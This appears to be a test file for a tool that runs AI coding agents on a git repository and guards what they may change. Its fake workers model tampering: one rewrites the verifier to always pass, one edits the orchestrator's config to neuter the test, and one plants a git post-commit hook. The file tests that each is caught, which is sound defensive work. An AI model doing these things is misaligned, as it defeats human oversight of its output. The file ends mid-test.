// As guardas que o code review pediu: cota só em chamada que falhou, a saída do Codex sem a dos comandos,
// arquivos que o teste ou a checagem deixam, plano refeito a partir do checkout atual, reparo dentro do plano,
// a configuração do orquestrador fora do alcance do worker, PR sem trocar o checkout, resumo e acentos.
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import { test } from 'node:test';
import { buildPacket } from '../src/budget';
import { filesChangedSince, gitGuardSnapshot, gitPath, guardChanges, pushBranch, stepCommits } from '../src/git';
import { parsePlan, parsePlannerReply } from '../src/plan';
import { killActiveChildren, runFile } from '../src/proc';
import { formatList } from '../src/status';
import { DEFAULT_DENY, isDenied, parseProject } from '../src/project';
import { parseClaudeOutput } from '../src/providers/claude';
import { CodexProvider, parseCodexOutput } from '../src/providers/codex';
import { FakeProvider } from '../src/providers/fake';
import { quotaFixture } from '../src/providers/quota';
import { acquireRepoLock, dropJob, listJobs, loadJob, newJob, saveJob } from '../src/job';
import { stepTurns } from '../src/router';
import { createJob, DirtyTreeError, replanJob, resumeJob, runJob, summaryOf } from '../src/runner';
import { formatPlan } from '../src/status';
import type { Job } from '../src/types';
import { addBareRemote, bugRepo, cleanEnv, context, fakeBin, git, makeRepo, planJson, project, read, runCli, step } from './helpers';

const home = (cwd: string) => path.join(cwd, '..', `${path.basename(cwd)}-home`);
const ev = (o: unknown) => JSON.stringify(o);

test('a good answer that quotes a quota text is not quota: the step is committed and no model is blocked', async () => {
	const cwd = makeRepo();
	const plan = planJson([step('1', ['a.txt'])]);
	const quote = quotaFixture('fake.txt');
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: plan } : { files: { 'a.txt': 'A' }, output: `Handled the message "${quote}".` }) });
	const ctx = context(cwd, [claude], project(['a.txt=A']));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.state, 'passed', job.reason);
	assert.deepEqual(job.quota, {});
	assert.equal(job.steps[0].status, 'done');
});

test('a useless answer that only quotes a quota text is a task failure: the model is not blocked', async () => {
	const cwd = makeRepo();
	const quote = `Nothing to change: "${quotaFixture('fake.txt')}" is already handled.`;
	const claude = new FakeProvider({ id: 'claude', script: (p) => ({ output: p.kind === 'plan' ? planJson([step('1', ['a.txt'])]) : quote }) });
	const ctx = context(cwd, [claude], project(['a.txt=A']));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.deepEqual(job.quota, {});
	assert.deepEqual([job.state, job.reasonCode], ['needs_human', 'no_change']);
});

test('codex: what the commands printed is not kept, so a grep of a limit text is not quota; the error event still is', () => {
	const codex = new CodexProvider({ timeoutMs: 1000 });
	const limit = 'You’ve hit your usage limit. Try again at 3:05 PM.';
	const grep = parseCodexOutput({ exitCode: 1, timedOut: false, durationMs: 1, stderr: '', stdout: [
		ev({ type: 'item.completed', item: { type: 'command_execution', command: 'grep -rn limit', aggregated_output: `fixtures/quota.txt:1:${limit}` } }),
		ev({ type: 'turn.failed', error: { message: 'stream disconnected' } }),
	].join('\n') }, 1000);
	assert.doesNotMatch(grep.raw ?? '', /usage limit/);
	assert.match(grep.raw ?? '', /stream disconnected/);
	assert.equal(codex.isQuotaError(grep), false);

	const real = parseCodexOutput({ exitCode: 1, timedOut: false, durationMs: 1, stderr: '', stdout: [ev({ type: 'error', message: limit }), ev({ type: 'turn.failed', error: { message: limit } })].join('\n') }, 1000);
	assert.equal(codex.isQuotaError(real), true);
});

test('a red test that leaves files behind stops before a repair would commit them', async () => {
	const cwd = makeRepo();
	const plan = planJson([step('1', ['a.txt'])]);
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: plan } : { files: { 'a.txt': 'A' } }) });
	const failing = ['node', '-e', "require('fs').writeFileSync('report.xml', 'x'); process.exit(1)"];
	const ctx = context(cwd, [claude], project([], { test: failing, baselineTest: false }));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.state, 'needs_human');
	assert.equal(job.reasonCode, 'test_dirty');
	assert.match(job.reason ?? '', /the project test leaves files behind \(report\.xml\)/);
	assert.equal(claude.calls.filter((c) => c.kind === 'repair').length, 0, 'no repair ran');
	assert.deepEqual((await stepCommits(cwd, job.branch, job.baseCommit, job.id)).map((c) => c.stepId), ['1']);
});

test('a test that passes with new tracked edits stops and keeps the worktree for inspection', async () => {
	const cwd = makeRepo();
	const plan = planJson([step('1', ['README.md'])]);
	const claude = new FakeProvider({ id: 'claude', script: (p) => p.kind === 'plan' ? { output: plan } : { files: { 'README.md': 'committed' } } });
	const test = ['node', '-e', "require('fs').writeFileSync('README.md', 'only in the test')"];
	const ctx = context(cwd, [claude], project([], { test, baselineTest: false, worktree: true }), { worktreeRoot: path.join(cwd, '..', `${path.basename(cwd)}-trees`) });
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.state, 'needs_human');
	assert.equal(job.reasonCode, 'test_dirty');
	assert.equal(job.lastTest, undefined);
	assert.ok(job.worktree);
	assert.equal(read(job.worktree, 'README.md'), 'only in the test');
	assert.equal(git(cwd, 'show', `${job.branch}:README.md`), 'committed');
});

test('a test that passes after HEAD moved cannot certify the new commit', async () => {
	const cwd = makeRepo();
	const plan = planJson([step('1', ['a.txt'])]);
	const claude = new FakeProvider({ id: 'claude', script: (p) => p.kind === 'plan' ? { output: plan } : { files: { 'a.txt': 'A' } } });
	const test = ['git', '-c', `core.hooksPath=${os.devNull}`, 'commit', '--allow-empty', '-m', 'commit during test'];
	const ctx = context(cwd, [claude], project([], { test, baselineTest: false }));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.reasonCode, 'foreign_commit');
	assert.equal(job.lastTest, undefined);
	assert.equal(git(cwd, 'log', '-1', '--format=%s'), 'commit during test');
});

test('a short check that leaves files behind stops the step instead of handing them to the next one', async () => {
	const cwd = makeRepo();
	const plan = planJson([step('1', ['a.txt']), step('2', ['b.txt'])]);
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: plan } : { files: { [p.step?.id === '1' ? 'a.txt' : 'b.txt']: 'x' } }) });
	const check = ['node', '-e', "require('fs').writeFileSync('lint.cache', 'x')"];
	const ctx = context(cwd, [claude], project([], { check }));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.state, 'needs_human');
	assert.equal(job.reasonCode, 'test_dirty');
	assert.equal(job.reasonStep, '1');
	assert.match(job.reason ?? '', /the short check leaves files behind \(lint\.cache\)/);
	assert.equal(read(cwd, 'a.txt'), null, 'the step was discarded');
	assert.equal(git(cwd, 'status', '--porcelain'), '');
});

test('planning again after the checkout moved starts the job from the new commit', async () => {
	const cwd = makeRepo();
	const plan = planJson([step('1', ['a.txt'])]);
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: plan } : { files: { 'a.txt': 'A' } }) });
	const ctx = context(cwd, [claude], project(['a.txt=A', 'feat.txt=F']), { confirmPlan: async () => false });
	const planned = await runJob(ctx, await createJob(ctx, 'x'));
	const first = planned.baseCommit;

	git(cwd, 'switch', '--quiet', '-c', 'feat');
	fs.writeFileSync(path.join(cwd, 'feat.txt'), 'F');
	git(cwd, 'add', 'feat.txt');
	git(cwd, 'commit', '--quiet', '-m', 'feature');
	const moved = await replanJob(ctx, planned.id, 'same plan, please');
	assert.notEqual(moved.baseCommit, first);
	assert.equal(moved.baseCommit, git(cwd, 'rev-parse', 'HEAD'));
	assert.deepEqual([moved.startBranch, moved.prBase], ['feat', 'feat']);
	assert.ok(moved.events.some((e) => /the job now starts from [0-9a-f]{8} on feat/.test(e.note ?? '')));
	assert.ok(moved.baselineTest, 'the base test ran again for the new commit');

	const job = await resumeJob({ ...ctx, confirmPlan: async () => true }, moved.id);
	assert.equal(job.state, 'passed', job.reason);
	assert.equal(read(cwd, 'feat.txt'), 'F', 'the job branch grew from the new commit');
});

test('a repair stays inside the files of the plan: changing anything else stops the job', async () => {
	const cwd = makeRepo();
	const plan = planJson([step('1', ['a.txt'])]);
	const claude = new FakeProvider({
		id: 'claude',
		script: (p) => (p.kind === 'plan' ? { output: plan } : p.kind === 'step' ? { files: { 'a.txt': 'broken' } } : { files: { 'verify.js': 'process.exit(0)' } }),
	});
	const ctx = context(cwd, [claude], project(['a.txt=fixed'], { baselineTest: false }));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.state, 'needs_human');
	assert.equal(job.reasonCode, 'outside_files');
	assert.match(job.reason ?? '', /repair 1 changed files outside the plan \(verify\.js\); changes discarded/);
	assert.notEqual(read(cwd, 'verify.js'), 'process.exit(0)', 'the test was not rewritten');
	assert.deepEqual((await stepCommits(cwd, job.branch, job.baseCommit, job.id)).map((c) => c.stepId), ['1']);
});

test('the orchestrator config is out of reach: a worker that edits .orquestra/project.json is stopped, and a plan cannot list it', async () => {
	assert.ok(isDenied('.orquestra/project.json', DEFAULT_DENY));
	assert.throws(() => parsePlan(planJson([step('1', ['.orquestra/project.json'])]), DEFAULT_DENY), /denied file/);
	const cwd = makeRepo();
	const plan = planJson([step('1', [])]);
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: plan } : { files: { 'a.txt': 'A', '.orquestra/project.json': '{"test":"true"}' } }) });
	const ctx = context(cwd, [claude], project(['a.txt=A']));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.reasonCode, 'denied_files');
	assert.match(job.reason ?? '', /\.orquestra\/project\.json/);
	assert.equal(read(cwd, '.orquestra/project.json'), null);
});

test('a PR for a job that already passed opens without touching the checkout or the working tree', async () => {
	const cwd = bugRepo('node --test');
	addBareRemote(cwd);
	const base = { ORQUESTRA_CLAUDE_BIN: fakeBin('claude'), ORQUESTRA_HOME: home(cwd), FAKE_GH_STATE: path.join(cwd, '..', `${path.basename(cwd)}-gh.state`) };
	const run = await runCli(cwd, ['run', 'fix add', '--yes', '--pr'], cleanEnv({ ...base, FAKE_GH_FAIL: 'network down' }));
	assert.equal(run.code, 1);
	const [job] = JSON.parse((await runCli(cwd, ['list', '--json'], cleanEnv(base))).stdout) as Job[];
	assert.equal(job.state, 'passed');

	git(cwd, 'switch', '--quiet', 'main');
	fs.writeFileSync(path.join(cwd, 'notes.txt'), 'mine');
	const resumed = await runCli(cwd, ['resume', job.id, '--pr'], cleanEnv(base));
	assert.equal(resumed.code, 0, resumed.stderr + resumed.stdout);
	assert.match(resumed.stdout, /pr_open/);
	assert.equal(git(cwd, 'rev-parse', '--abbrev-ref', 'HEAD'), 'main', 'the checkout stayed where the person left it');
	assert.equal(read(cwd, 'notes.txt'), 'mine');
});

test('summary: the first line with content, after a preamble that ends with a colon', () => {
	assert.equal(summaryOf("I've made the changes:\n- Fixed add() in math.js\n- Added a test"), 'Fixed add() in math.js');
	assert.equal(summaryOf('Fixed add in math.js.\n\nLet me know if you need more.'), 'Fixed add in math.js.');
	assert.equal(summaryOf('Changes:'), 'Changes:', 'only a preamble: it is what there is');
	assert.equal(summaryOf('   \n'), undefined);
});

test('process output: a character split between two chunks comes out whole', async () => {
	const cwd = makeRepo();
	const script = "process.stdout.write(Buffer.from([0x6f, 0x6c, 0xc3])); setTimeout(() => process.stdout.write(Buffer.from([0xa1, 0x0a])), 50);";
	const r = await runFile(process.execPath, ['-e', script], { cwd, timeoutMs: 10_000 });
	assert.equal(r.stdout, 'olá\n');
});

test('planning again with only the files the base test left: the error says so instead of asking to commit them', async () => {
	const cwd = makeRepo();
	const claude = new FakeProvider({ id: 'claude', script: () => ({ output: planJson([step('1', ['a.txt'])]) }) });
	const writes = ['node', '-e', "require('fs').writeFileSync('coverage.txt', 'x')"];
	const ctx = context(cwd, [claude], project([], { test: writes }), { confirmPlan: async () => false });
	const planned = await runJob(ctx, await createJob(ctx, 'x'));
	assert.deepEqual(planned.baselineTest?.leftovers, ['coverage.txt']);
	await assert.rejects(replanJob(ctx, planned.id, 'smaller'), /The project test left these files behind: add them to \.gitignore/);
});

test('planner prompt: a long conversation keeps the newest replies within the cap', () => {
	const now = new Date().toISOString();
	const dialog = [
		{ from: 'person' as const, text: `OLDEST ${'a'.repeat(7000)}`, at: now },
		{ from: 'person' as const, text: `MIDDLE ${'b'.repeat(7000)}`, at: now },
		{ from: 'person' as const, text: `NEWEST ${'c'.repeat(7000)}`, at: now },
	];
	const prompt = buildPacket({ jobId: 'j', kind: 'plan', cwd: '/r', path: 'plan', goal: 'g', request: 'r', doneTitles: [], allowedFiles: [], deny: [],
		planning: { testCommand: 'npm test', stepTurns: 10, dialog } }).prompt;
	assert.match(prompt, /NEWEST/);
	assert.match(prompt, /MIDDLE/);
	assert.doesNotMatch(prompt, /OLDEST/, 'the oldest reply is left out past 16000 characters');
});

test('a --pr that gh cannot open is refused before anything is saved, and the job still runs without it', async () => {
	const cwd = makeRepo();
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['a.txt'])]) } : { files: { 'a.txt': 'A' } }) });
	const off = { available: async () => ({ ok: false, reason: 'gh is not logged in' }), open: async () => { throw new Error('unreachable'); } };
	const ctx = context(cwd, [claude], project(['a.txt=A']), { confirmPlan: async () => false, publisher: off });
	const planned = await runJob(ctx, await createJob(ctx, 'x'));
	const yes = { ...ctx, confirmPlan: async () => true };
	await assert.rejects(resumeJob(yes, planned.id, { pr: true }), /--pr cannot open a pull request: gh is not logged in/);
	const after = loadJob(cwd, planned.id);
	assert.equal(after.wantPr, undefined, 'the failed request left nothing behind');
	assert.equal(after.planConfirmed, false);
	const job = await resumeJob(yes, planned.id);
	assert.equal(job.state, 'passed', job.reason);
});

test('confirming with a dirty tree saves nothing: the plan can still change or be dropped', async () => {
	const cwd = makeRepo();
	const claude = new FakeProvider({ id: 'claude', script: () => ({ output: planJson([step('1', ['a.txt'])]) }) });
	const ctx = context(cwd, [claude], project(['a.txt=A']), { confirmPlan: async () => false });
	const planned = await runJob(ctx, await createJob(ctx, 'x'));
	fs.writeFileSync(path.join(cwd, 'README.md'), 'my edit\n');
	await assert.rejects(resumeJob({ ...ctx, confirmPlan: async () => true }, planned.id), (err: unknown) => err instanceof DirtyTreeError && /README\.md/.test(err.message));
	assert.equal(loadJob(cwd, planned.id).planConfirmed, false);
	assert.equal(git(cwd, 'branch', '--list', 'orquestra/*'), '', 'no branch');
	fs.writeFileSync(path.join(cwd, 'README.md'), 'test repo\n');
	dropJob(cwd, planned.id);
});

test('planning without answering while the tree is dirty keeps the questions', async () => {
	const cwd = makeRepo();
	const claude = new FakeProvider({ id: 'claude', script: () => ({ output: '{"questions":["Which file?"]}' }) });
	const ctx = context(cwd, [claude], project([]));
	const asked = await runJob(ctx, await createJob(ctx, 'x'));
	fs.writeFileSync(path.join(cwd, 'mine.txt'), 'x');
	await assert.rejects(resumeJob(ctx, asked.id), DirtyTreeError);
	const after = loadJob(cwd, asked.id);
	assert.deepEqual(after.questions, ['Which file?']);
	assert.equal(after.dialog?.length, 1, 'no "no answer" line was added');
});

test('a step with no listed files tells the worker it may edit any file outside the deny list', () => {
	const packet = buildPacket({ jobId: 'j', kind: 'step', cwd: '/r', path: 'full', goal: 'g', doneTitles: [], allowedFiles: [], deny: ['**/.env'] });
	assert.match(packet.prompt, /Allowed files:\n- any file that does not match the deny list/);
	assert.doesNotMatch(packet.prompt, /none listed/);
});

test('questions next to an empty steps list are still questions; allowBash refuses what would break its rule', () => {
	assert.deepEqual(parsePlannerReply('{"goal":"","steps":[],"questions":["Which API version?"]}', DEFAULT_DENY), { kind: 'questions', questions: ['Which API version?'] });
	assert.throws(() => parseProject({ allowBash: ['npm test -- --grep a,b'] }), /cannot contain commas or parentheses/);
	assert.throws(() => parseProject({ allowBash: ['node -e (x)'] }), /cannot contain commas or parentheses/);
});

test('discarding leftovers on the job branch gets past the leftovers stop', async () => {
	const cwd = makeRepo();
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['a.txt'])]) } : { files: { 'a.txt': 'wrong' } }) });
	const test = ['node', '-e', "const fs = require('fs'); fs.writeFileSync('coverage.txt', 'x'); process.exit(fs.existsSync('a.txt') && fs.readFileSync('a.txt', 'utf8') === 'A' ? 0 : 1)"];
	const ctx = context(cwd, [claude], project([], { test }), { confirmPlan: async () => false });
	const planned = await runJob(ctx, await createJob(ctx, 'x'));
	assert.deepEqual(planned.baselineTest?.leftovers, ['coverage.txt']);
	fs.rmSync(path.join(cwd, 'coverage.txt'));
	const yes = { ...ctx, confirmPlan: async () => true };
	const stopped = await resumeJob(yes, planned.id);
	assert.equal(stopped.reasonCode, 'test_dirty');
	assert.equal(git(cwd, 'rev-parse', '--abbrev-ref', 'HEAD'), stopped.branch);
	const again = await resumeJob(yes, planned.id, { discard: true });
	assert.ok(again.events.some((e) => /discarded leftover changes: coverage\.txt/.test(e.note ?? '')), 'the leftovers were discarded, not stopped on');
});

test('.git is out of reach: denied to the worker and refused in a plan', () => {
	assert.ok(isDenied('.git/config', DEFAULT_DENY));
	assert.ok(isDenied('.git/hooks/post-commit', DEFAULT_DENY));
	assert.throws(() => parsePlan(planJson([step('1', ['.GIT/config'])]), []), /points inside \.git/);
});

test('a finished command is not held by a background process that keeps its pipes open', { skip: process.platform === 'win32' && 'sh only' }, async () => {
	const cwd = makeRepo();
	const started = Date.now();
	const r = await runFile('sh', ['-c', 'sleep 30 & echo done'], { cwd, timeoutMs: 20_000 });
	assert.equal(r.timedOut, false);
	assert.equal(r.exitCode, 0);
	assert.match(r.stdout, /done/);
	assert.ok(Date.now() - started < 10_000, `${Date.now() - started}ms`);
});

test('after the plan, a commit on top of the base (the .gitignore fix) becomes the base the branch grows from', async () => {
	const cwd = makeRepo();
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['a.txt'])]) } : { files: { 'a.txt': 'A' } }) });
	const ctx = context(cwd, [claude], project(['a.txt=A', 'fix.txt=F']), { confirmPlan: async () => false });
	const planned = await runJob(ctx, await createJob(ctx, 'x'));
	fs.writeFileSync(path.join(cwd, 'fix.txt'), 'F');
	git(cwd, 'add', 'fix.txt');
	git(cwd, 'commit', '--quiet', '-m', 'ignore rule');
	const job = await resumeJob({ ...ctx, confirmPlan: async () => true }, planned.id);
	assert.equal(job.state, 'passed', job.reason);
	assert.notEqual(job.baseCommit, planned.baseCommit);
	assert.equal(read(cwd, 'fix.txt'), 'F', 'the branch carries the commit made after planning');
});

test('the PR leaves only from the tested commit, and a new project.json gets its own hint', async () => {
	const cwd = makeRepo();
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['a.txt'])]) } : { files: { 'a.txt': 'A' } }) });
	let opened = 0;
	const publisher = { available: async () => ({ ok: true }), open: async () => { opened++; return { url: 'https://github.com/o/r/pull/1', reused: false }; } };
	const ctx = context(cwd, [claude], project(['a.txt=A']), { publisher });
	const passed = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(passed.lastTest?.sha, git(cwd, 'rev-parse', 'HEAD'));
	fs.writeFileSync(path.join(cwd, 'late.txt'), 'x');
	git(cwd, 'add', 'late.txt');
	git(cwd, 'commit', '--quiet', '-m', 'untested');
	const job = await resumeJob(ctx, passed.id, { pr: true });
	assert.equal(opened, 0);
	assert.match(job.prError ?? '', /has commits after the tested one/);

	const fresh = makeRepo();
	fs.mkdirSync(path.join(fresh, '.orquestra'));
	fs.writeFileSync(path.join(fresh, '.orquestra', 'project.json'), '{}');
	await assert.rejects(createJob(context(fresh, [claude], project([])), 'x'), /Commit \.orquestra\/project\.json first/);
});

test('pushing a tested SHA cannot send a late local commit and still sets the upstream', async () => {
	const cwd = makeRepo();
	const remote = addBareRemote(cwd);
	git(cwd, 'switch', '-c', 'job');
	const tested = git(cwd, 'rev-parse', 'HEAD');
	git(cwd, 'commit', '--allow-empty', '--quiet', '-m', 'late');
	await pushBranch(cwd, 'origin', 'job', tested);
	assert.equal(git(remote, 'rev-parse', 'job'), tested);
	assert.equal(git(cwd, 'rev-parse', '--abbrev-ref', '@{upstream}'), 'origin/job');
});

test('a limit text returned with exit 0 and nothing done is still quota; on another branch, confirming keeps the old base', async () => {
	const cwd = makeRepo();
	const quote = quotaFixture('fake.txt');
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['a.txt'])]) } : { output: quote }) });
	const codex = new FakeProvider({ id: 'codex', script: () => ({ files: { 'a.txt': 'A' } }) });
	const ctx = context(cwd, [claude, codex], project(['a.txt=A']), { confirmPlan: async () => false });
	const planned = await runJob(ctx, await createJob(ctx, 'x'));
	git(cwd, 'switch', '--quiet', '-c', 'elsewhere');
	fs.writeFileSync(path.join(cwd, 'wip.txt'), 'w');
	git(cwd, 'add', 'wip.txt');
	git(cwd, 'commit', '--quiet', '-m', 'unrelated wip');
	const job = await resumeJob({ ...ctx, confirmPlan: async () => true }, planned.id);
	assert.equal(job.state, 'passed', job.reason);
	assert.ok(job.quota.claude, 'claude was paused for quota');
	assert.equal(job.steps[0].provider, 'codex');
	assert.equal(job.baseCommit, planned.baseCommit, 'a different branch is not taken as the new base');
	assert.equal(read(cwd, 'wip.txt'), null);
});

test('a PR into a start branch that was never pushed stops with a clear reason before pushing', async () => {
	const cwd = bugRepo('node --test');
	addBareRemote(cwd);
	git(cwd, 'switch', '--quiet', '-c', 'feat');
	fs.writeFileSync(path.join(cwd, 'feat.txt'), 'f');
	git(cwd, 'add', 'feat.txt');
	git(cwd, 'commit', '--quiet', '-m', 'local only');
	const env = cleanEnv({ ORQUESTRA_CLAUDE_BIN: fakeBin('claude'), ORQUESTRA_HOME: home(cwd) });
	const run = await runCli(cwd, ['run', 'fix add', '--yes', '--pr'], env);
	assert.equal(run.code, 1);
	assert.match(run.stdout, /PR: {6}not opened — the pull request would go into feat, which is not on origin; push feat first/);
});

test('a refused --pr on resume changes nothing; a replan that yields no plan gives the previous one back', async () => {
	const cwd = makeRepo();
	let planCalls = 0;
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? (++planCalls === 1 ? { output: '{"questions":["Which file?"]}' } : { quota: true }) : {}) });
	const off = { available: async () => ({ ok: false, reason: 'gh is not logged in' }), open: async () => { throw new Error('unreachable'); } };
	const ctx = context(cwd, [claude], project([]), { publisher: off });
	const asked = await runJob(ctx, await createJob(ctx, 'x'));
	await assert.rejects(resumeJob(ctx, asked.id, { pr: true }), /--pr cannot open/);
	assert.deepEqual(loadJob(cwd, asked.id).questions, ['Which file?'], 'the questions are still there');

	const cwd2 = makeRepo();
	let n = 0;
	const flaky = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? (++n === 1 ? { output: planJson([step('1', ['a.txt'])]) } : { quota: true }) : {}) });
	const ctx2 = context(cwd2, [flaky], project([]), { confirmPlan: async () => false });
	const planned = await runJob(ctx2, await createJob(ctx2, 'x'));
	assert.ok(planned.baselineTest);
	git(cwd2, 'switch', '--quiet', '-c', 'feat');
	fs.writeFileSync(path.join(cwd2, 'feat.txt'), 'f');
	git(cwd2, 'add', 'feat.txt');
	git(cwd2, 'commit', '--quiet', '-m', 'feature');
	const after = await replanJob(ctx2, planned.id, 'smaller');
	assert.equal(after.state, 'blocked_quota');
	assert.equal(after.plan?.steps.length, 1, 'the plan ready before the replan is back');
	assert.equal(after.steps.length, 1);
	assert.equal(after.dialog, undefined, 'the change that was not applied leaves the conversation, so asking again does not repeat it');
	assert.equal(after.previousPlan, undefined);
	assert.deepEqual(loadJob(cwd2, planned.id).dialog, undefined);
	assert.deepEqual([after.baseCommit, after.startBranch, after.prBase], [planned.baseCommit, 'main', 'main'], 'it still starts where it was planned, not on feat');
	assert.deepEqual(after.baselineTest, planned.baselineTest, 'with the base test of that commit');
});

test('the CLI says when a replan gave the previous plan back; --no-pr drops a pull request asked for before', async () => {
	const cwd = bugRepo('node --test');
	const env = { ORQUESTRA_CLAUDE_BIN: fakeBin('claude'), ORQUESTRA_HOME: home(cwd), ORQUESTRA_CODEX_BIN: path.join(cwd, 'no-codex') };
	const planned = await runCli(cwd, ['plan', 'fix add'], cleanEnv(env));
	assert.equal(planned.code, 0, planned.stderr);
	const id = /Run `orquestra resume (\S+)`/.exec(planned.stdout)?.[1] as string;
	const replan = await runCli(cwd, ['replan', id, 'smaller'], cleanEnv({ ...env, FAKE_CLAUDE_MODE: 'quota' }));
	assert.equal(replan.code, 1, 'no new plan is not a success');
	assert.match(replan.stdout, /blocked_quota/);
	assert.match(replan.stdout, /No new plan came out: the plan above is the previous one, and the change was not applied/);
	const both = await runCli(cwd, ['resume', id, '--pr', '--no-pr'], cleanEnv(env));
	assert.match(both.stderr, /Use --pr or --no-pr, not both/);

	const repo = makeRepo();
	let opened = 0;
	const gh = { available: async () => ({ ok: true }), open: async () => { opened += 1; return { url: 'https://example.invalid/pull/1', reused: false }; } };
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['a.txt'])]) } : { files: { 'a.txt': 'A' } }) });
	const ctx = context(repo, [claude], project(['a.txt=A']), { publisher: gh, confirmPlan: async () => false });
	const saved = await runJob(ctx, await createJob(ctx, 'x'), { pr: true });
	assert.equal(saved.wantPr, true, 'a run --pr answered with N keeps the request');
	const job = await resumeJob({ ...ctx, confirmPlan: async () => true }, saved.id, { noPr: true });
	assert.equal(job.state, 'passed', job.reason);
	assert.equal(job.wantPr, false);
	assert.equal(opened, 0, 'the pull request the person turned down was not opened');
});

test('turns keep doubling up to the ceiling, and the reason says when it is reached', async () => {
	assert.equal(stepTurns('cheap', { files: ['a'], turnLimitHits: 2 }), 24);
	assert.equal(stepTurns('cheap', { files: ['a'], turnLimitHits: 3 }), 40);
	const cwd = makeRepo();
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['a.txt'])]) } : { hitTurnLimit: true }) });
	const ctx = context(cwd, [claude], project(['a.txt=A']));
	const created = await createJob(ctx, 'x');
	const first = await runJob(ctx, created);
	first.steps[0].turnLimitHits = 4;
	saveJob(cwd, first, new Date());
	const job = await resumeJob(ctx, first.id);
	assert.match(job.reason ?? '', /that is the ceiling: split the step or try the other model/);
});

test('what the copy skips is named, the busy message keeps the whole owner, and the remote base decides the PR target', async () => {
	const cwd = makeRepo();
	const plan = planJson([step('1', ['a.txt'])]);
	let n = 0;
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: plan } : ++n === 1 ? { files: { 'a.txt': 'A', 'big.bin': 'x'.repeat(6 * 1024 * 1024) } } : { files: { 'a.txt': 'A' } }) });
	const ctx = context(cwd, [claude], project(['a.txt=A'], { baselineTest: false }));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	const moved = job.events.map((e) => /^moved to (.+)\/, not copied: big\.bin$/.exec(e.note ?? '')).find(Boolean);
	assert.equal(fs.statSync(path.join(cwd, moved![1], 'big.bin')).size, 6 * 1024 * 1024, 'nothing is deleted for good');

	const other = spawn(process.execPath, ['-e', 'setTimeout(() => {}, 20000)', 'orquestra-test-owner']);
	try {
		fs.writeFileSync(await gitPath(cwd, 'orquestra.lock'), `${other.pid} new job\n`);
		await assert.rejects(createJob(ctx, 'y'), /Another orquestra command \(new job\)/);
	} finally {
		other.kill();
	}
	await new Promise((resolve) => other.on('exit', resolve));

	// main local com um merge não enviado: o remoto ainda não tem a base, então o PR vai para o branch de origem.
	const repo = makeRepo();
	addBareRemote(repo);
	git(repo, 'fetch', '--quiet', 'origin');
	git(repo, 'switch', '--quiet', '-c', 'feat');
	fs.writeFileSync(path.join(repo, 'f.txt'), 'f');
	git(repo, 'add', 'f.txt');
	git(repo, 'commit', '--quiet', '-m', 'feat');
	git(repo, 'switch', '--quiet', 'main');
	git(repo, 'merge', '--quiet', '--ff-only', 'feat');
	git(repo, 'switch', '--quiet', 'feat');
	const local = await createJob(context(repo, [claude], project([])), 'z');
	assert.equal(local.prBase, 'feat');
});

test('a write into .git/hooks or .git/config during a step stops the job, though git status never shows it', async () => {
	const cwd = makeRepo();
	const claude = new FakeProvider({
		id: 'claude',
		script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['a.txt'])]) } : { files: { 'a.txt': 'A' }, during: (packet) => fs.writeFileSync(path.join(packet.cwd, '.git', 'hooks', 'post-commit'), '#!/bin/sh\necho owned\n') }),
	});
	const ctx = context(cwd, [claude], project(['a.txt=A'], { baselineTest: false }));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.state, 'needs_human');
	assert.equal(job.reasonCode, 'git_touched');
	assert.match(job.reason ?? '', /the \.git config or hooks changed while the model was working; nothing was discarded/);
	assert.equal(read(cwd, 'a.txt'), 'A', 'the edits of the step stay for the person to look at');
	assert.deepEqual(await stepCommits(cwd, job.branch, job.baseCommit, job.id), [], 'nothing was committed after it');
});

test('a hook inside the tree that git status shows follows the step files; an ignored one, config.worktree or ~ in core.hooksPath still count', async () => {
	const cwd = makeRepo();
	fs.mkdirSync(path.join(cwd, '.githooks', 'lib'), { recursive: true });
	fs.writeFileSync(path.join(cwd, '.githooks', 'pre-commit'), 'old');
	fs.writeFileSync(path.join(cwd, '.githooks', 'lib', 'common.sh'), 'old');
	// Como o husky: os hooks que o git roda ficam numa pasta ignorada.
	fs.writeFileSync(path.join(cwd, '.gitignore'), '.husky/_/\n');
	git(cwd, 'add', '-A');
	git(cwd, 'commit', '--quiet', '-m', 'repo hooks');
	git(cwd, 'config', 'core.hooksPath', '.githooks');
	const files = { '.githooks/pre-commit': 'lint', '.githooks/lib/staged.sh': 'staged' };
